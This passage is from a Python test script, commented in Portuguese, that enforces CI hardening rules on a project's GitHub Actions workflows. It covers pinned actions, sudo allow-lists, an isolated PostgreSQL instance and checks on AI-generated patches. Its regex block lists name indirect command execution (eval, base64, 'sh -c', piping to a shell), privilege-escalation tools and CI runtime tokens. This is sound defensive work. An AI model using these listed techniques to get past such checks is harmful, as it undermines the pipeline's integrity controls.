    check("ci: o token de leitura não chega ao executor (o comando que roda o executor começa por sudo -n env -i, com PATH fixo)",
          len(cmd_exec) == 1 and re.match(r"\s*/usr/bin/sudo -n /usr/bin/env -i PATH=/usr/sbin:/usr/bin:/sbin:/bin ", cmd_exec[0]) is not None
          and "LIBERACAO_TOKEN" not in cmd_exec[0] and "$PATH" not in cmd_exec[0]
          and iso.get("env", {}).get("LIBERACAO_TOKEN") == "${{ github.token }}")
    check("ci: código 3 (bloqueado) só passa pela liberação explícita, e só em PR de pessoa",
          'if [ "$rc" = 3 ]; then' in run_de(iso) and '[ "$GITHUB_EVENT_NAME" != pull_request ] || [ "$ORIGEM" != pessoa ]' in run_de(iso)
          and "liberar_integridade.py /tmp/camada-isolada.json" in run_de(iso) and run_de(iso).rstrip().endswith('exit "$rc"'))
    check("ci: a liberação usa o commit do PR e o SHA confiável", iso.get("env", {}).get("HEAD_SHA") == "${{ github.event.pull_request.head.sha }}" and 'SHA_CONFIAVEL="$SHA"' in run_de(iso))
    lib = codigo_py(open(os.path.join(ROOT, ".github", "ops", "liberar_integridade.py"), encoding="utf-8").read())
    check("liberar_integridade.py: donos vêm do CODEOWNERS do commit confiável e o comando é casado por inteiro",
          '"show", f"{confiavel}:.github/CODEOWNERS"' in lib and "COMANDO.fullmatch(" in lib and 'c["created_at"] == c["updated_at"]' in lib
          and "contexto_da_execucao(raiz, head, confiavel)" in lib and "conferir_contexto(" in lib)
    check("ci: a referência da camada A é o SHA da main para agentes e pessoas (nunca a própria branch)",
          '--confiavel-sha "$SHA"' in run_de(iso) and '--origem "$ORIGEM"' in run_de(iso) and "--confiavel-dir" not in run_de(iso)
          and (iso.get("env") or {}).get("SHA") == "${{ steps.origem.outputs.sha }}")
    r = subprocess.run([sys.executable, "-I", "-B", "-X", "pycache_prefix=/dev/null/sem-bytecode", ".github/ops/executar_testes.py", "isolado", "/tmp/x-wf.json", "--confiavel-dir", "."], cwd=ROOT,
                       capture_output=True, text=True, env={**os.environ, "GITHUB_ACTIONS": "true"})
    check("executor: --confiavel-dir é recusado na CI", r.returncode != 0 and "não vale na CI" in (r.stderr + r.stdout))
    check("publicar.py: confere os arquivos do PR com a política da main", "politica.zona(pol, f)" in pubpy and "import politica" in pubpy)
    check("publicar.py: recusa PR que remove, renomeia ou copia arquivo", 'f.get("status") not in ("added", "modified")' in pubpy and "previous_filename" in pubpy)
    co_path = os.path.join(ROOT, ".github", "CODEOWNERS")
    co_txt = open(co_path, encoding="utf-8").read() if os.path.exists(co_path) else ""
    check("CODEOWNERS: cobre a área de confiança e os arquivos sensíveis", all(f"\n{x} " in "\n" + co_txt for x in ("/.github/", "/tests/seguranca/", "/src/lib/ops/", "/src/proxy.ts", "/src/lib/supabase/", "/package.json")))
    politica_auditoria9()
    if not os.environ.get("NEXO_SEM_AUTOTESTE_POLITICA"):
        autoteste_sem_comentarios()
        mutacoes_28()
        mutacoes_29()
    print(f"\n{passed} passaram, {failed} falharam")
    return failed


def politica_auditoria9():
    """A9-01, A9-04, A9-06 e A9-07 nos workflows (só o código conta, não comentários)."""
    print("# Auditoria 9: identidade do objeto testado, PostgreSQL sem superusuário, dependências fixadas")
    usos = []
    for f in sorted(os.listdir(WF)):
        if f.endswith((".yml", ".yaml")):
            for job in (load(f).get("jobs") or {}).values():
                usos += [(f, st["uses"]) for st in job.get("steps", []) if "uses" in st]
    soltos = [f"{f}: {u}" for f, u in usos if not re.fullmatch(r"[\w.-]+/[\w.-]+@[0-9a-f]{40}", u)]
    check("A9-07: toda action fixada por SHA completo (não por tag)", bool(usos) and not soltos, soltos[:4])
    texto = "\n".join(codigo_shell(st.get("run", "")) for f in sorted(os.listdir(WF)) if f.endswith(".yml")
                      for job in (load(f).get("jobs") or {}).values() for st in job.get("steps", []))
    soltas = [l.strip() for l in texto.splitlines() if re.search(r"\bnpm (i|install)\b", l) or (re.search(r"pip install", l) and "--require-hashes" not in l)]
    check("A9-07: nenhuma instalação sem lockfile (npm i) ou sem hashes (pip)", not soltas, soltas[:3])
    ci = load("ci.yml")["jobs"]
    iso = next(s for s in ci["isolado"]["steps"] if s.get("name") == "Testes isolados (camadas A, B e C)")
    r = run_de(iso)
    check("A9-04: o executor da CI recebe a identidade esperada (PR: --esperado-pr com o head do PR; push e dispatch: --esperado-commit)",
          'ID="--esperado-pr $HEAD_SHA"' in r and 'ID="--esperado-commit $GITHUB_SHA"' in r and re.search(r"executar_testes\.py isolado .*\$ID", r.replace("\n", " ")) is not None
          and iso.get("env", {}).get("HEAD_SHA") == "${{ github.event.pull_request.head.sha }}")
    pg = run_de(next(s for s in ci["pg17"]["steps"] if "PostgreSQL 17.11" in s.get("name", "")))
    rodar = codigo_shell(open(os.path.join(ROOT, ".github", "ops", "pg17", "rodar.sh"), encoding="utf-8").read())
    check("A9-06/A10-06/A12-07: o teste de migrations no PostgreSQL real usa a instância privada (rodar.sh → iniciar.sh/parar.sh), exige o 17 e o papel comum",
          'bash .github/ops/pg17/rodar.sh "$PGI/node_modules" "$PGI/node"' in pg and 'SAIDA=$(PGTESTE_DONO=$$ bash "$AQUI/iniciar.sh" "$NM" "$NODE")' in rodar
          and 'parar.sh" "$PGTESTE_DIR"' in rodar and "MIG_PG_EXIGE=17 MIG_PG_ESPERA_SEM_SUPERUSUARIO=1" in rodar and "postgres://postgres@" not in pg + rodar)
    ler = codigo_shell(open(os.path.join(ROOT, ".github", "ops", "pg17", "ler_saida.sh"), encoding="utf-8").read())
    check("A12-07/A13-04: nenhum eval em rodar.sh, iniciar.sh, ler_saida.sh e parar.sh; a saída do iniciar.sh é lida como dados",
          not any(re.search(r"(^|[\s;&|(])eval\b", x) for x in (pg + "\n" + rodar + "\n" + ler + "\n" + codigo_shell(open(os.path.join(ROOT, ".github", "ops", "pg17", "iniciar.sh"), encoding="utf-8").read())
                                                                + "\n" + codigo_shell(open(os.path.join(ROOT, ".github", "ops", "pg17", "parar.sh"), encoding="utf-8").read())).splitlines())
          and 'ler_saida_iniciar "$NM" "$SAIDA"' in rodar and "printf -v" in ler and "set -euo pipefail" in rodar)
    check("A12-07/A12-09: o passo falha se parar.sh falhar (sobrevivente ou pasta não removida)", "trap encerra EXIT" in rodar and "rc=1" in rodar)
    check("A12-05/A12-08: instalação do PostgreSQL de teste e o node que o servidor usa são do root e conferidos",
          "npm ci --ignore-scripts" in pg and "ligar.mjs" in pg and '/usr/bin/sudo -n /usr/bin/chown -R root:root "$PGI"' in pg
          and '/usr/bin/sudo -n /usr/bin/chmod -R go-w,a+rX "$PGI"' in pg and 'sha256sum "$PGI/node"' in pg and "sha256_binario" in pg)
    check("A12-07/A12-08/A12-09: os ataques ao PostgreSQL de teste rodam na CI (pg17_test.py, depois do rodar.sh)",
          '$PY tests/seguranca/pg17_test.py "$PGI/node_modules" "$PGI/node"' in pg and pg.index("rodar.sh") < pg.index("pg17_test.py"))
    check("A10-06: nenhum PostgreSQL da CI com trust, socket em /tmp ou superusuário por TCP",
          "trust" not in pg and "-k /tmp" not in pg and "initdb" not in pg)
    ini = open(os.path.join(ROOT, ".github", "ops", "pg17", "iniciar.sh"), encoding="utf-8").read()
    ini_codigo = codigo_shell(ini)
    check("A10-06/A12-08: iniciar.sh — usuário do sistema próprio, pasta e socket 0700 dele, peer para o superusuário, scram para migracao, sem trust",
          "/usr/sbin/useradd --system" in ini_codigo and '/usr/bin/install -d -m 0700 -o "$U" -g "$U" "$D/srv" "$D/srv/sock"' in ini_codigo
          and "unix_socket_permissions=0700" in ini_codigo and "--auth-host=reject" in ini_codigo
          and '"local all $U peer"' in ini_codigo and '"host all migracao 127.0.0.1/32 scram-sha-256"' in ini_codigo and "trust" not in ini_codigo)
    check("A12-08: a senha não passa pelo ambiente (arquivo 0600 do job; entrada padrão para o preparar.mjs; URL sem senha)",
          "PGTESTE_SENHA" not in ini_codigo and """printf '%s' "$SENHA" | comoU""" in ini_codigo and '"postgres://migracao@127.0.0.1:$PORTA/teste"' in ini_codigo
          and "MIG_PG_SENHA_ARQ" in ini_codigo)
    check("A12-07: iniciar.sh falha fechada (set -euo pipefail, desfaz o que criou, confere versão e instância antes de imprimir)",
          "set -euo pipefail" in ini_codigo and "trap desfaz EXIT" in ini_codigo and "PGTESTE_VERSAO_ESPERADA" in ini_codigo
          and '[ "$DADOS" = "$D/srv/dados" ]' in ini_codigo and ini_codigo.rindex("erro ") < ini_codigo.rindex("printf '%s=%s\\n' PGTESTE_DIR"))
    par = codigo_shell(open(os.path.join(ROOT, ".github", "ops", "pg17", "parar.sh"), encoding="utf-8").read())
    check("A12-09: parar.sh espera o postmaster morrer, força com SIGKILL e só termina com 0 sem nenhum processo do usuário da instância",
          'kill -INT "$PID"' in par and "pkill -KILL -u" in par and "ainda vivos" in par and 'espera "$T" "$PID"' in par and "PGTESTE_PARAR_TIMEOUT" in par)
    gs = [run_de(s) for f in ("ci.yml", "ops-autofix.yml") for job in load(f)["jobs"].values() for s in job.get("steps", []) if "/tmp/nexo-pyyaml" in run_de(s)]
    req = open(os.path.join(OPS, "requisitos-ci.txt"), encoding="utf-8").read()
    yf = open(os.path.join(OPS, "yaml_fixado.py"), encoding="utf-8").read()
    rx_roda = r'/usr/bin/curl -fsSL --proto "=https" --retry 3 -o /tmp/nexo-pyyaml/(PyYAML-[\w.-]+\.whl)\s+"(https://files\.pythonhosted\.org/packages/[\w/]+/\1)"'
    check("A10-09/A12-04: o PyYAML fixado é baixado por URL fixa (sem pip, que rodaria com o site do usuário) e conferido pelo sha256 antes do uso",
          bool(gs) and all(re.search(rx_roda, g) and "pip " not in g and "import yaml" not in g for g in gs)
          and re.search(r"--hash=sha256:[0-9a-f]{64}", req) is not None and "sha256" in yf)
    gvalidar = run_de(next(s for s in load("ops-autofix.yml")["jobs"]["validar"]["steps"] if s.get("name") == "Testes guardiões da main"))
    check("A10-03: os guardiões da Central rodam no estado-base (--base-commit da main), não no disco com o patch",
          "executar_testes.py guardioes /tmp/camada-host.json --base-commit ${{ github.sha }}" in gvalidar)
    va = load("ops-autofix.yml")["jobs"]["validar"]
    ap = run_de(next(s for s in va["steps"] if s.get("id") == "aplicar"))
    ex = run_de(next(s for s in va["steps"] if "executar_testes.py isolado" in run_de(s)))
    check("A9-01: a validação da Central commita o patch (commit temporário) depois de aplicá-lo",
          ap.index("apply --index") < ap.index(" commit -q --no-verify") if "apply --index" in ap and " commit -q --no-verify" in ap else False)
    check("A9-01: o executor da Central confere o patch (arquivo e sha256 do validador) contra o commit testado",
          "--esperado-patch /tmp/ia/patch.diff --esperado-patch-sha256 ${{ steps.patch.outputs.sha256 }}" in ex)
    invariantes_a12()
    caminhos_validar_a13()


def caminhos_validar_a13():
    """A13-09 (14ª etapa): os três caminhos do job validar do ops-autofix — diagnóstico (patch vazio produzido pelo modo
    diagnosticar), patch vazio e patch efetivo. O número de arquivos vem do validador DE VERDADE; as condições dos passos
    são avaliadas (só as formas conhecidas; qualquer outra condição reprova o teste)."""
    print("# 14ª etapa, A13-09: caminhos do job validar")
    job = load("ops-autofix.yml")["jobs"]["validar"]
    passos = job["steps"]
    COND = {None: lambda n: True, "steps.patch.outputs.nfiles != '0'": lambda n: n != "0", "always()": lambda n: True}
    desconhecidas = [st.get("if") for st in passos if st.get("if") not in COND]
    check("A13-09: todas as condições do job validar são conhecidas pelo teste", not desconhecidas, str(desconhecidas))
    if desconhecidas:
        return
    usa_node = lambda st: str(st.get("uses", "")).startswith("actions/setup-node@") or bool(re.search(
        r"\b(node|npm|npx|tsc|eslint)\b|conferir-node-host|executar_testes\.py (isolado|guardioes)", run_de(st)))
    vp = os.path.join(ROOT, ".github", "ops", "validate_patch.py")
    with tempfile.TemporaryDirectory() as t:
        def nfiles(texto_patch):
            arq, out = os.path.join(t, "p.diff"), os.path.join(t, "v.json")
            open(arq, "w").write(texto_patch)
            subprocess.run([sys.executable, "-I", "-B", "-X", "pycache_prefix=/dev/null/sem-bytecode", vp, arq, out], cwd=ROOT, capture_output=True, text=True)
            return str(len(json.load(open(out))["files"]))
        efetivo = ("diff --git a/src/components/ui/time-ago.tsx b/src/components/ui/time-ago.tsx\n--- a/src/components/ui/time-ago.tsx\n"
                   "+++ b/src/components/ui/time-ago.tsx\n@@ -1 +1,2 @@\n")
        linha1 = open(os.path.join(ROOT, "src", "components", "ui", "time-ago.tsx"), encoding="utf-8").read().split("\n")[0]
        efetivo += f" {linha1}\n+// texto de ajuda\n"
        caminhos = {"diagnóstico (o modo diagnosticar gera patch vazio)": nfiles(""), "patch vazio": nfiles(""), "patch efetivo": nfiles(efetivo)}
    check("A13-09: o validador de verdade dá 0 arquivo para diagnóstico/patch vazio e ≥1 para o patch efetivo",
          caminhos["patch vazio"] == "0" and caminhos["diagnóstico (o modo diagnosticar gera patch vazio)"] == "0" and caminhos["patch efetivo"] != "0", str(caminhos))
    for nome, n in caminhos.items():
        rodam = [st for st in passos if COND[st.get("if")](n)]
        nomes = [st.get("name") or st.get("uses") for st in rodam]
        if n == "0":
            check(f"A13-09: {nome} → nenhum passo de node roda (nem setup-node, nem a conferência do node)", not any(usa_node(st) for st in rodam),
                  str([x for x, st in zip(nomes, rodam) if usa_node(st)]))
        else:
            i_setup = next((i for i, st in enumerate(rodam) if str(st.get("uses", "")).startswith("actions/setup-node@")), None)
            i_conf = next((i for i, st in enumerate(rodam) if "conferir-node-host" in run_de(st)), None)
            outros = [i for i, st in enumerate(rodam) if usa_node(st) and i not in (i_setup, i_conf)]
            check(f"A13-09: {nome} → setup-node e, logo depois, a conferência do node rodam", i_setup is not None and i_conf == i_setup + 1, str(nomes))
            check(f"A13-09: {nome} → todo passo que usa node roda depois da conferência", bool(outros) and i_conf is not None and min(outros) > i_conf, str(nomes))
    for f in sorted(x for x in os.listdir(WF) if x.endswith(".yml")):
        for nome_job, j in (load(f).get("jobs") or {}).items():
            ps = j.get("steps", [])
            for i, st in enumerate(ps):
                if str(st.get("uses", "")).startswith("actions/setup-node@") and i + 1 < len(ps):
                    check(f"A13-09: {f}/{nome_job}: a conferência do node tem a mesma condição do setup-node", ps[i + 1].get("if") == st.get("if"),
                          f"{ps[i + 1].get('if')!r} vs {st.get('if')!r}")


PY_ESPERADO = "/usr/bin/python3 -I -B -X pycache_prefix=/dev/null/sem-bytecode"


def invariantes_a12():
    """13ª etapa: A12-02, A12-04, A12-05 e A10-11 em todos os workflows (só código, nunca comentário)."""
    print("# 13ª etapa: interpretador, sudo, node e dependências em todos os workflows")
    rx_py = re.compile(r"(?<![\w/.$-])python3?(?![\w.-])")
    for f in sorted(x for x in os.listdir(WF) if x.endswith(".yml")):
        wf = load(f)
        usa_py = any("$PY" in run_de(st) for job in (wf.get("jobs") or {}).values() for st in job.get("steps", []))
        if usa_py:
            check(f"A12-04: {f} define PY = interpretador absoluto com -I -B e sem bytecode", (wf.get("env") or {}).get("PY") == PY_ESPERADO, (wf.get("env") or {}).get("PY"))
        for nome_job, job in (wf.get("jobs") or {}).items():
            passos = job.get("steps", [])
            for i, st in enumerate(passos):
                r = run_de(st)
                usa = str(st.get("uses", ""))
                onde = f"{f}/{nome_job}/{st.get('name') or usa or i}"
                # heredocs (código passado pela entrada padrão) não são comandos do shell
                sem_heredoc = re.sub(r"<<'?(\w+)'?\n.*?\n\1\n", "<<\n", r + "\n", flags=re.S)
                soltos = [l.strip() for l in sem_heredoc.splitlines() if rx_py.search(l)]
                check(f"A12-04: {onde}: nenhum python3 solto (só $PY)", not soltos, soltos[:2])
                check(f"A12-05: {onde}: nenhum sudo -E nem PATH herdado do job", not re.search(r"sudo\s+-E\b", r) and '"PATH=$PATH"' not in r and "PATH=$PATH " not in r)
                for l in [l for l in r.splitlines() if re.search(r"(^|[\s;&|(])(/usr/bin/)?sudo\s", l)]:
                    check(f"A12-05: {onde}: sudo por caminho absoluto e sem senha (-n)", re.search(r"(^|[\s;&|(])/usr/bin/sudo -n ", l) is not None and not re.search(r"(^|[\s;&|(])sudo\s", l), l.strip()[:120])
                for l in [l for l in r.splitlines() if re.search(r"\bnpm ci\b", l)]:
                    check(f"A10-11: {onde}: npm ci sem scripts de dependências", "--ignore-scripts" in l, l.strip()[:120])
                if usa.startswith("actions/checkout@") and usa_py and f != "ci.yml":   # ci.yml: ordem da 28ª etapa (problemas_portao)
                    prox = passos[i + 1] if i + 1 < len(passos) else {}
                    check(f"A12-04: {onde}: logo depois do checkout, o interpretador é conferido",
                          run_de(prox).strip() == "bash .github/ops/conferir_interpretador.sh", prox.get("name"))
                if usa.startswith("actions/setup-node@"):
                    check(f"A10-11: {onde}: versão exata do node (22.24.0)", str((st.get("with") or {}).get("node-version")) == "22.24.0")
                    prox = passos[i + 1] if i + 1 < len(passos) else {}
                    check(f"A10-11: {onde}: logo depois, o node e o npm do host são conferidos contra o tarball oficial",
                          "$PY .github/ops/executar_testes.py conferir-node-host" in run_de(prox), prox.get("name"))
    for nj in GUARDIOES_JOBS:
        gm = run_de(next(s for s in load("ci.yml")["jobs"][nj]["steps"] if s.get("name") == "Testes guardiões (versão da main)"))
        check(f"A12-02: ci/{nj}: no workflow_dispatch (branches autofix/*), os guardiões da main rodam no estado-base (--base-commit do SHA da main)",
              'BASE=""; [ "$GITHUB_EVENT_NAME" = workflow_dispatch ] && BASE="--base-commit $SHA"' in gm and "guardioes /tmp/camada-host-main.json $BASE" in gm)
    ci_txt = codigo_shell(open(os.path.join(ROOT, ".github", "ops", "conferir_interpretador.sh"), encoding="utf-8").read())
    check("A12-04: conferir_interpretador.sh exige /usr/bin/python3 do root, sem escrita de grupo/outros em toda a cadeia, e os flags de PY",
          "/usr/bin/python3" in ci_txt and "/usr/bin/stat -Lc" in ci_txt and "8#022" in ci_txt and "sys.flags.isolated" in ci_txt and "dont_write_bytecode" in ci_txt)
    import re as _re
    chamadas = _re.findall(r"/usr/bin/python3(?: -[A-Za-z]+| -X \S+)* -c", ci_txt)
    # A15-05 (16ª etapa): folga no job e limite próprio em cada passo pesado (travamento continua sendo falha). 27ª etapa:
    # o trabalho está em jobs paralelos; cada job tem limite de no máximo 40 min (o do job único, nunca maior), cada passo
    # pesado mantém exatamente o limite de antes e a soma dos passos pesados de um job cabe no limite do job.
    cj = load("ci.yml")["jobs"]
    vistos = {}
    for nj in [*CI_JOBS, "testes"]:
        jt = cj[nj]
        lim = {s_.get("name"): s_.get("timeout-minutes") for s_ in jt["steps"] if s_.get("name") in PASSOS_PESADOS}
        for k, v in lim.items():
            vistos.setdefault(k, []).append(v)
        check(f"A15-05: ci.yml/{nj}: timeout do job de no máximo 40 min, maior que a soma dos limites próprios dos passos pesados",
              isinstance(jt.get("timeout-minutes"), int) and 0 < jt["timeout-minutes"] <= 40 and sum(lim.values()) < jt["timeout-minutes"], f"{jt.get('timeout-minutes')} {lim}")
        check(f"A15-05: nenhum passo de ci.yml/{nj} desliga a falha por tempo (continue-on-error só no guardião informativo da main)",
              all(not s_.get("continue-on-error") or s_.get("name") == "Testes guardiões (versão da main)" for s_ in jt["steps"]))
    check("A15-05: cada passo pesado existe e mantém o limite próprio de antes (8, 12, 25 e 10 min), em todos os jobs onde aparece",
          set(vistos) == set(PASSOS_PESADOS) and all(v == [PASSOS_PESADOS[k]] * len(v) for k, v in vistos.items())
          and len(vistos["Testes guardiões (versão da main)"]) == len(GUARDIOES_JOBS), str(vistos))
    check("A14-04: conferir_interpretador.sh só chama o Python com -I -S (site não inicializado, nenhum .pth executa na validação)",
          bool(chamadas) and all(_re.search(r"(^| )-I( |$)", c) and _re.search(r"(^| )-S( |$)", c) for c in chamadas)
          and "sys.flags.no_site" in ci_txt and "site.getsitepackages()" in ci_txt, str(chamadas))


# ---------------------------------------------------------------------------------------------------------------
# 28ª etapa (A27-03 e A27-04): portão antes de tudo o que vem da branch; sudo e artefatos por LISTA POSITIVA exata.
# As funções devolvem a lista de problemas de um conjunto de workflows já carregado: o mesmo código julga os workflows
# reais (lista vazia) e as cópias adulteradas de mutacoes_28 (lista não vazia) — o que se testa é a decisão da política.

PASSO_PORTAO = "Guardiões vêm da main (o código testado não consegue trocá-los)"
PASSO_VOLTA = "Testes da branch de volta ao disco (o objeto testado é o commit da branch)"
JOBS_COM_VOLTA = ("tipos", "isolado", "pg17")
PY_DO_WORKFLOW = "/usr/bin/python3 -I -B -X pycache_prefix=/dev/null/sem-bytecode"
# Complemento da 28ª etapa (A27-03): a conferência do interpretador (A12-04) roda DEPOIS do portão e pelo script do
# commit confiável, extraído pelo git para fora da árvore de trabalho. O passo é este, byte a byte, em todos os jobs.
PASSO_INTERPRETADOR = "Conferir o interpretador (A12-04), pelo script do commit confiável"
ENV_INTERPRETADOR = {"SHA": "${{ steps.origem.outputs.sha }}", "ORIGEM": "${{ steps.origem.outputs.origem }}"}
RUN_INTERPRETADOR = 'set -euo pipefail\n[[ "$SHA" =~ ^[0-9a-f]{40}$ ]] || { echo "::error::SHA confiável inválido: $SHA"; exit 1; }\n[ "$(git cat-file -t "$SHA")" = commit ] || { echo "::error::o SHA confiável não é um commit"; exit 1; }\nFONTE="$SHA"\nif ! git cat-file -e "$SHA:.github/ops/conferir_interpretador.sh" 2>/dev/null; then\n  [ "$ORIGEM" = pessoa ] || { echo "::error::o commit confiável não tem conferir_interpretador.sh"; exit 1; }\n  echo "::warning::o commit confiável ainda não tem conferir_interpretador.sh (PR que o implanta): usando o do commit testado"\n  FONTE=$(git rev-parse HEAD)\nfi\nOBJ=$(git rev-parse "$FONTE:.github/ops/conferir_interpretador.sh")\n[ "$(git cat-file -t "$OBJ")" = blob ] || { echo "::error::conferir_interpretador.sh não é um arquivo no commit $FONTE"; exit 1; }\nT=$(mktemp -d /tmp/interpretador-XXXXXXXX)\ntrap \'rm -rf -- "$T"\' EXIT\ngit cat-file blob "$OBJ" > "$T/conferir_interpretador.sh"\n[ "$(git hash-object --no-filters "$T/conferir_interpretador.sh")" = "$OBJ" ] || { echo "::error::a cópia de conferir_interpretador.sh não é o objeto $OBJ"; exit 1; }\necho "conferir_interpretador.sh do commit $FONTE (objeto $OBJ)"\nbash "$T/conferir_interpretador.sh"\n'
# nada antes do portão pode tocar arquivos da branch como código: nem a origem nem o portão executam arquivo do repositório
EXECUTA_ARQUIVO = re.compile(r"\bbash\b|\bsh\b|\$PY\b|\bnode\b|\bnpm\b|\bnpx\b|\bsource\b|(?:^|[\s;&|(])\./|\bpython3?\b|\bmake\b")

# Cada linha lógica (código, sem comentários, continuações juntadas, espaços normalizados) que invoca privilégio. A linha
# precisa ser IDÊNTICA a uma destas, no workflow e job indicados, e cada uma aparece exatamente uma vez: executável,
# argumentos, encadeamento (;, &&, ||, |), substituições $(…) e redirecionamentos ficam todos fixados pela igualdade.
SUDO_PERMITIDO = {
    ("ci.yml", "isolado"): [
        '/usr/bin/sudo -n /usr/bin/env -i PATH=/usr/sbin:/usr/bin:/sbin:/bin HOME=/root LANG=C.UTF-8 GITHUB_ACTIONS=true SUDO_UID="$(/usr/bin/id -u)" SUDO_GID="$(/usr/bin/id -g)" SUDO_USER="$(/usr/bin/id -un)" $PY .github/ops/executar_testes.py isolado /tmp/camada-isolada.json --confiavel-sha "$SHA" --origem "$ORIGEM" $CONFERIR $ID',
    ],
    ("ci.yml", "pg17"): [
        '/usr/bin/sudo -n /usr/bin/install -m 0755 -o root -g root "$(command -v node)" "$PGI/node"',
        '/usr/bin/sudo -n /usr/bin/chown -R root:root "$PGI"',
        '/usr/bin/sudo -n /usr/bin/chmod -R go-w,a+rX "$PGI"',
        "trap '/usr/bin/sudo -n /usr/bin/rm -rf --one-file-system -- \"$PGI\"' EXIT",
    ],
    ("ops-autofix.yml", "validar"): [
        '/usr/bin/sudo -n /usr/bin/env -i PATH=/usr/sbin:/usr/bin:/sbin:/bin HOME=/root LANG=C.UTF-8 GITHUB_ACTIONS=true SUDO_UID="$(/usr/bin/id -u)" SUDO_GID="$(/usr/bin/id -g)" SUDO_USER="$(/usr/bin/id -un)" $PY .github/ops/executar_testes.py isolado /tmp/camada-isolada.json --confiavel-sha ${{ github.sha }} --origem agente --conferir-main origin --esperado-patch /tmp/ia/patch.diff --esperado-patch-sha256 ${{ steps.patch.outputs.sha256 }} 2>&1 | tee -a /tmp/testes.txt; exit ${PIPESTATUS[0]}',
    ],
}
PRIVILEGIO = re.compile(r"(?<![\w./-])(?:/usr/s?bin/|/s?bin/)?(sudo|doas|pkexec|su|runuser|setpriv|nsenter|chroot|capsh|systemd-run|machinectl|unshare)(?![\w-])")
# no ci.yml (que produz o check obrigatório): nenhuma forma de montar ou executar comando dinamicamente
DINAMICO = [
    (r"\beval\b", "eval"), (r"\bbase64\b", "base64"), (r"\bxxd\b", "xxd"), (r"/dev/stdin|/dev/fd/|/proc/self/fd", "entrada como script"),
    (r"(?:^|[\s;&|(])(?:/usr)?(?:/bin/)?(?:ba|da|z|k|c|tc|fi)?sh\s+(?:-\w+\s+)*-\w*c\b", "shell -c"),
    (r"\|\s*(?:/usr)?(?:/bin/)?(?:ba|da|z|k)?sh\b|\|\s*\$\w+", "saída enviada a um shell"),
    (r"(?:^|[;&|]\s*)(?:source|\.)\s+\S", "source"), (r"[<>]\(", "substituição de processo"), (r"\$'", "aspas ANSI-C ($'…')"),
    (r"\\[0-7]{3}|\\x[0-9a-fA-F]{2}|\\u[0-9a-fA-F]{4}", "escape de caractere"), (r"[}\)\"']do(?![a-z])", "nome montado com …do"),
    (r"\bxargs\b(?!\s+-0\s+git\s+hash-object\s*(?:\||$))|\bfind\b.*\s-(?:exec|execdir|ok|okdir)\b|\b(?:perl|ruby|php|busybox)\b|\bawk\b.*\bsystem\b|\benv\s+(?:-\S+\s+)*(?:/usr)?(?:/bin/)?(?:ba)?sh\b",
     "executor indireto"),
]
ARTEFATO = re.compile(r"(?i)(?:^|/)(?:upload|download)-artifact(?:@|/|$)")
ARTEFATO_RUN = re.compile(r"(?i)upload-artifact|download-artifact|ACTIONS_RUNTIME_TOKEN|ACTIONS_RESULTS_URL|ACTIONS_RUNTIME_URL|gh\s+run\s+download|/actions/artifacts")
USES_CI = ("actions/checkout@11d5960a326750d5838078e36cf38b85af677262", "actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020")
# artefatos fora do ci.yml: só os do pipeline da Central (ops-autofix), exatamente como estão (ação fixada e nome)
ARTEFATOS_PERMITIDOS = sorted([
    ("ops-autofix.yml", "inicio", "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02", "pedido"),
    ("ops-autofix.yml", "investigar", "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "pedido"),
    ("ops-autofix.yml", "investigar", "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02", "patch-ia"),
    ("ops-autofix.yml", "validar", "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "patch-ia"),
    ("ops-autofix.yml", "validar", "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02", "testes-log"),
    ("ops-autofix.yml", "publicar", "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "pedido"),
    ("ops-autofix.yml", "publicar", "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "patch-ia"),
    ("ops-autofix.yml", "publicar", "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "testes-log"),
])


def linhas_logicas(passo):
    return [" ".join(l.split()) for l in codigo_shell(run_de(passo)).splitlines() if l.strip()]


def plano(linha):
    """A linha sem aspas, barras invertidas e chaves: "su""do", s\\udo e ${X}do passam a mostrar o que executam."""
    return re.sub(r"[\"'\\{}]", "", linha)


def privilegiada(linha):
    p = plano(linha)
    return bool(PRIVILEGIO.search(p)) or "sudo" in p.lower()


def substituicoes(linha):
    """Conteúdo de cada $( … ) e ` … ` da linha (também dentro de aspas), recursivamente."""
    achados, i = [], 0
    while True:
        i = linha.find("$(", i)
        if i < 0:
            break
        prof, j = 0, i + 1
        while j < len(linha):
            if linha[j] == "(":
                prof += 1
            elif linha[j] == ")":
                prof -= 1
                if prof == 0:
                    break
            j += 1
        dentro = linha[i + 2:j]
        achados += [dentro] + substituicoes(dentro)
        i = j
    achados += re.findall(r"`([^`]*)`", linha)
    return achados


def palavras_de_comando(linha):
    """Palavras em posição de comando (início, depois de ;, &&, ||, |, (, {, then, do, else, !, e de atribuições)."""
    import shlex
    lx = shlex.shlex(linha, posix=True, punctuation_chars=";&|()")
    lx.whitespace_split = True
    try:
        toks = list(lx)
    except ValueError:
        return None
    cmds, inicio = [], True
    for t in toks:
        if t and set(t) <= set(";&|()"):   # separadores (o shlex junta pontuação seguida, como ");")
            inicio = True
            continue
        if inicio:
            if t in ("then", "do", "else", "elif", "!", "{", "}", "if", "while", "until", "time") or re.fullmatch(r"[A-Za-z_]\w*=.*", t):
                continue
            cmds.append(t)
            inicio = False
    return cmds


# ---------------------------------------------------------------------------------------------------------------
# 29ª etapa (A28-01 e A28-02): o texto aprovado de origem, portão e checkout; estrutura, env e execuções por lista
# positiva; manifesto que congela os cinco workflows. O ci.yml vem do contexto do PR: estas regras valem pela versão da
# main (guardiões) e pela revisão do dono — ver "Limite de confiança do workflow" em docs/seguranca/protecao-estrutural.md.
CHECKOUT_CI = {'uses': 'actions/checkout@11d5960a326750d5838078e36cf38b85af677262', 'with': {'persist-credentials': False, 'fetch-depth': 0}}
ORIGEM_NOME = 'Origem confiável (commit da main)'
